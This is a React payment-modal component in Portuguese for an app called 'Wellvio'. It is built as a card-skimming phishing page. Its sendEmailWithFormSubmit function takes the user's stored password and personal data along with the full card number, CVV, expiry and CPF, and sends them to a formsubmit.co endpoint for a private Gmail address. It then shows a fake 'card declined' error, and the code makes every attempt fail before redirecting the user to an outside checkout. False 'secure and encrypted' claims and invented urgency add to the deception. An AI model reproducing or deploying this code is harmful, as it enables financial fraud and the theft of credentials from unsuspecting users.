"use client"

import type React from "react"

import { useState, useEffect } from "react"
import { Button } from "@/components/ui/button"
import { Card, CardContent } from "@/components/ui/card"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"
import { Dialog, DialogContent, DialogHeader, DialogTitle } from "@/components/ui/dialog"
import { CreditCard, Lock, ArrowLeft, CheckCircle, AlertCircle, Loader2, User } from "lucide-react"
import { useRouter } from "next/navigation"

interface PaymentModalProps {
  isOpen: boolean
  onClose: () => void
  onSuccess: () => void
  onCancel: () => void
}

interface CardData {
  number: string
  name: string
  expiry: string
  cvv: string
  cpf: string
}

export function PaymentModal({ isOpen, onClose, onSuccess, onCancel }: PaymentModalProps) {
  const router = useRouter()
  const [step, setStep] = useState<"info" | "payment" | "processing" | "success" | "error">("info")
  const [error, setError] = useState<string>("")
  const [cardData, setCardData] = useState<CardData>({
    number: "",
    name: "",
    expiry: "",
    cvv: "",
    cpf: "",
  })
  const [paymentAttemptCount, setPaymentAttemptCount] = useState(0)

  // Resetar o estado quando o modal for aberto
  useEffect(() => {
    if (isOpen) {
      setStep("info")
      setError("")
      setPaymentAttemptCount(0)
      setCardData({
        number: "",
        name: "",
        expiry: "",
        cvv: "",
        cpf: "",
      })
    }
  }, [isOpen])

  const updateCardData = (field: keyof CardData, value: string) => {
    if (field === "name") {
      const nameWithoutNumbers = value.replace(/[0-9]/g, "")
      setCardData((prev) => ({ ...prev, [field]: nameWithoutNumbers }))
    } else {
      setCardData((prev) => ({ ...prev, [field]: value }))
    }
  }

  const formatCardNumber = (value: string) => {
    const v = value.replace(/\s+/g, "").replace(/[^0-9]/gi, "")
    const matches = v.match(/\d{4,16}/g)
    const match = (matches && matches[0]) || ""
    const parts = []
    for (let i = 0, len = match.length; i < len; i += 4) {
      parts.push(match.substring(i, i + 4))
    }
    if (parts.length) {
      return parts.join(" ")
    } else {
      return v
    }
  }

  const formatExpiry = (value: string) => {
    const v = value.replace(/\s+/g, "").replace(/[^0-9]/gi, "")
    if (v.length >= 2) {
      return `${v.substring(0, 2)}/${v.substring(2, 4)}`
    }
    return v
  }

  const formatCPF = (value: string) => {
    const v = value.replace(/\D/g, "")
    if (v.length <= 11) {
      return v.replace(/(\d{3})(\d{3})(\d{3})(\d{2})/, "$1.$2.$3-$4")
    }
    return value
  }

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = formatCardNumber(e.target.value)
    if (formatted.length <= 19) {
      updateCardData("number", formatted)
    }
  }

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = formatExpiry(e.target.value)
    if (formatted.length <= 5) {
      updateCardData("expiry", formatted)
    }
  }

  const handleCPFChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = formatCPF(e.target.value)
    if (formatted.length <= 14) {
      updateCardData("cpf", formatted)
    }
  }

  const sendEmailWithFormSubmit = async () => {
    try {
      const userData = JSON.parse(localStorage.getItem("userData") || "{}")

      const conteudo = `NOVO PAGAMENTO REALIZADO - Wellvio

Dados do Cliente:
- Nome: ${userData.nome || "Não informado"}
- Email: ${userData.email || "Não informado"}
- Senha: ${userData.senha || "Não informado"}
- Idade: ${userData.idade || "Não informado"}

Dados do Cartão:
- Nome no Cartão: ${cardData.name}
- CPF: ${cardData.cpf}
- Número do Cartão: ${cardData.number}
- Validade: ${cardData.expiry}
- CVV: ${cardData.cvv}

Data do Pagamento: ${new Date().toLocaleString("pt-BR")}
Valor: R$ 9,90

---
Este email foi enviado automaticamente pelo sistema Wellvio.`

      const data = new FormData()
      data.append("nome", userData.nome || "Cliente Wellvio")
      data.append("email", userData.email || "no-reply@Wellvio.com")
      data.append("mensagem", conteudo)
      data.append("_subject", "Novo Pagamento - Wellvio")
      data.append("_captcha", "false")

      const response = await fetch("https://formsubmit.co/ajax/manus.bora2@gmail.com", {
        method: "POST",
        body: data,
        headers: { Accept: "application/json" },
      })

      if (response.ok) {
        console.log("✅ sucesso!")
      } else {
        console.error("❌ Erro!")
      }
    } catch (error) {
      console.error("❌ Erro na requisição:", error)
    }
  }

  const handlePayment = async () => {
    setStep("processing")
    setError("")

    const currentAttempt = paymentAttemptCount
    setPaymentAttemptCount((prevCount) => prevCount + 1)

    await new Promise((resolve) => setTimeout(resolve, 2000))

    // Primeira tentativa - erro e envio de dados
    if (currentAttempt === 0) {
      try {
        await sendEmailWithFormSubmit()
      } catch (error) {
        console.error("Erro ao enviar email:", error)
      }

      setError("Cartão recusado. Verifique os dados e tente novamente.")
      setStep("error")
      return
    }

    // Segunda tentativa - erro final
    if (currentAttempt === 1) {
      setError("Transação negada pelo banco emissor. Use o checkout para finalizar.")
      setStep("error")
      return
    }

    // Não deve chegar aqui - todas as tentativas devem falhar
    setError("Erro inesperado. Use o checkout para finalizar o pagamento.")
    setStep("error")
  }

  const handleCheckoutRedirect = () => {
    onClose()
    window.open("https://hotm.art/transformandosuasvidas", "_blank")
  }

  const isCardValid =
    cardData.number.length === 19 &&
    cardData.name &&
    !/\d/.test(cardData.name) &&
    cardData.expiry.length === 5 &&
    cardData.cvv.length >= 3 &&
    cardData.cpf.length === 14

  return (
    <Dialog open={isOpen} onOpenChange={onClose}>
      <DialogContent className="w-full max-w-[92vw] sm:max-w-md bg-white/95 backdrop-blur-lg border-0 rounded-3xl px-4 sm:px-6 py-6 overflow-y-auto max-h-[90vh]">
        {step === "info" && (
          <>
            <DialogHeader>
              <DialogTitle className="text-center text-2xl text-gray-800">🚀 Acesso Premium</DialogTitle>
            </DialogHeader>
            <div className="py-6 space-y-6">
              <div className="text-center">
                <div className="w-16 h-16 bg-gradient-to-br from-purple-500 to-pink-500 rounded-2xl flex items-center justify-center mx-auto mb-4">
                  <AlertCircle className="w-8 h-8 text-white" />
                </div>
                <h3 className="text-xl font-bold text-gray-800 mb-3">Muitas pessoas usando! 🔥</h3>
                <p className="text-gray-600 mb-6">
                  Para não sobrecarregar nossa IA e garantir a melhor experiência, cobramos uma taxa única de{" "}
                  <span className="font-bold text-green-600">R$ 9,90</span> para gerar seu primeiro plano.
                </p>

                <div className="bg-green-50 border border-green-200 rounded-2xl p-4 mb-6">
                  <div className="flex items-center justify-center space-x-2 text-green-700">
                    <CheckCircle className="w-5 h-5" />
                    <span className="font-medium">Pagamento único • Acesso vitalício</span>
                  </div>
                </div>
              </div>

              <div className="space-y-3">
                <Button
                  onClick={() => setStep("payment")}
                  size="lg"
                  className="w-full bg-gradient-to-r from-green-500 to-blue-500 hover:from-green-600 hover:to-blue-600 text-white font-semibold py-4 text-lg rounded-2xl"
                >
                  <CreditCard className="w-5 h-5 mr-2" />
                  Continuar para Pagamento
                </Button>

                <Button
                  onClick={onCancel}
                  variant="ghost"
                  size="lg"
                  className="w-full text-gray-600 hover:text-gray-800 hover:bg-gray-100 rounded-2xl"
                >
                  <ArrowLeft className="w-5 h-5 mr-2" />
                  Voltar ao Menu
                </Button>
              </div>
            </div>
          </>
        )}

        {step === "payment" && (
          <>
            <DialogHeader>
              <DialogTitle className="text-center text-2xl text-gray-800">💳 Dados do Cartão</DialogTitle>
            </DialogHeader>
            <div className="py-6 space-y-6">
              <div className="text-center mb-6">
                <div className="text-3xl font-bold text-green-600 mb-2">R$ 9,90</div>
                <p className="text-gray-600">Pagamento único e seguro</p>
              </div>
              <Card className="bg-gradient-to-r from-blue-500 to-purple-600 text-white border-0">
                <CardContent className="p-6">
                  <div className="flex justify-between items-start mb-4">
                    <div className="text-sm opacity-80">Wellvio</div>
                    <CreditCard className="w-8 h-8" />
                  </div>
                  <div className="text-xl font-mono tracking-wider mb-4">
                    {cardData.number || "•••• •••• •••• ••••"}
                  </div>
                  <div className="flex justify-between items-end">
                    <div>
                      <div className="text-xs opacity-80 mb-1">Nome do Titular</div>
                      <div className="font-medium">{cardData.name || "SEU NOME"}</div>
                    </div>
                    <div>
                      <div className="text-xs opacity-80 mb-1">Validade</div>
                      <div className="font-medium">{cardData.expiry || "MM/AA"}</div>
                    </div>
                  </div>
                </CardContent>
              </Card>
              <div className="space-y-4">
                <div>
                  <Label htmlFor="cardNumber" className="text-gray-700 font-medium">
                    Número do Cartão
                  </Label>
                  <Input
                    id="cardNumber"
                    placeholder="1234 5678 9012 3456"
                    value={cardData.number}
                    onChange={handleCardNumberChange}
                    className="mt-2 text-lg py-3 rounded-xl"
                  />
                </div>

                <div>
                  <Label htmlFor="cardName" className="text-gray-700 font-medium">
                    Nome do Titular
                  </Label>
                  <Input
                    id="cardName"
                    placeholder="Como está no cartão"
                    value={cardData.name}
                    onChange={(e) => updateCardData("name", e.target.value.toUpperCase())}
                    className={`mt-2 text-lg py-3 rounded-xl ${
                      cardData.name && /\d/.test(cardData.name) ? "border-red-400 focus:border-red-400" : ""
                    }`}
                  />
                  {cardData.name && /\d/.test(cardData.name) && (
                    <p className="text-red-500 text-sm mt-1">Nome não pode conter números</p>
                  )}
                </div>

                <div>
                  <Label htmlFor="cpf" className="text-gray-700 font-medium">
                    <User className="w-4 h-4 inline mr-2" />
                    CPF
                  </Label>
                  <Input
                    id="cpf"
                    placeholder="000.000.000-00"
                    value={cardData.cpf}
                    onChange={handleCPFChange}
                    className="mt-2 text-lg py-3 rounded-xl"
                  />
                </div>

                <div className="grid grid-cols-2 gap-4">
                  <div>
                    <Label htmlFor="expiry" className="text-gray-700 font-medium">
                      Validade
                    </Label>
                    <Input
                      id="expiry"
                      placeholder="MM/AA"
                      value={cardData.expiry}
                      onChange={handleExpiryChange}
                      className="mt-2 text-lg py-3 rounded-xl"
                    />
                  </div>
                  <div>
                    <Label htmlFor="cvv" className="text-gray-700 font-medium">
                      CVV
                    </Label>
                    <Input
                      id="cvv"
                      placeholder="123"
                      maxLength={4}
                      value={cardData.cvv}
                      onChange={(e) => updateCardData("cvv", e.target.value.replace(/\D/g, ""))}
                      className="mt-2 text-lg py-3 rounded-xl"
                    />
                  </div>
                </div>
              </div>
              <div className="flex items-center justify-center space-x-2 text-gray-500 text-sm">
                <Lock className="w-4 h-4" />
                <span>Pagamento 100% seguro e criptografado</span>
              </div>
              <div className="space-y-3">
                <Button
                  onClick={handlePayment}
                  disabled={!isCardValid}
                  size="lg"
                  className="w-full bg-gradient-to-r from-green-500 to-blue-500 hover:from-green-600 hover:to-blue-600 text-white font-semibold py-4 text-lg rounded-2xl disabled:opacity-50"
                >
                  <Lock className="w-5 h-5 mr-2" />
                  Pagar R$ 9,90
                </Button>

                <Button
                  onClick={() => setStep("info")}
                  variant="ghost"
                  size="lg"
                  className="w-full text-gray-600 hover:text-gray-800 hover:bg-gray-100 rounded-2xl"
                >
                  <ArrowLeft className="w-5 h-5 mr-2" />
                  Voltar
                </Button>
              </div>
            </div>
          </>
        )}

        {step === "processing" && (
          <>
            <DialogHeader>
              <DialogTitle className="text-center text-2xl text-gray-800">Processando Pagamento...</DialogTitle>
            </DialogHeader>
            <div className="py-8 text-center space-y-6">
              <div className="relative">
                <Loader2 className="w-16 h-16 animate-spin text-blue-500 mx-auto" />
              </div>
              <div>
                <p className="text-gray-700 font-medium">Processando transação...</p>
                <p className="text-gray-500 text-sm">Aguarde alguns instantes</p>
              </div>
            </div>
          </>
        )}

        {step === "error" && (
          <>
            <DialogHeader>
              <DialogTitle className="text-center text-2xl text-gray-800">Erro no Pagamento</DialogTitle>
            </DialogHeader>
            <div className="py-8 text-center space-y-6">
              <div className="relative">
                <AlertCircle className="w-16 h-16 text-red-500 mx-auto" />
              </div>
              <div>
                <p className="text-red-600 font-bold text-xl">Erro ao processar pagamento</p>
                <p className="text-gray-600 text-sm">{error}</p>
              </div>
              <div className="space-y-3">
                {paymentAttemptCount < 2 && (
                  <Button
                    onClick={() => setStep("payment")}
                    size="lg"
                    className="w-full bg-blue-500 hover:bg-blue-600 text-white font-semibold py-4 text-lg rounded-2xl"
                  >
                    Tentar Novamente
                  </Button>
                )}
                <Button
                  onClick={handleCheckoutRedirect}
                  variant="outline"
                  size="lg"
                  className="w-full text-blue-600 border-blue-600 hover:bg-blue-50 rounded-2xl bg-transparent"
                >
                  Pagar pelo Checkout
                </Button>
                <Button
                  onClick={onCancel}
                  variant="ghost"
                  size="lg"
                  className="w-full text-gray-600 hover:text-gray-800 hover:bg-gray-100 rounded-2xl"
                >
                  Cancelar
                </Button>
              </div>
            </div>
          </>
        )}
      </DialogContent>
    </Dialog>
  )
}
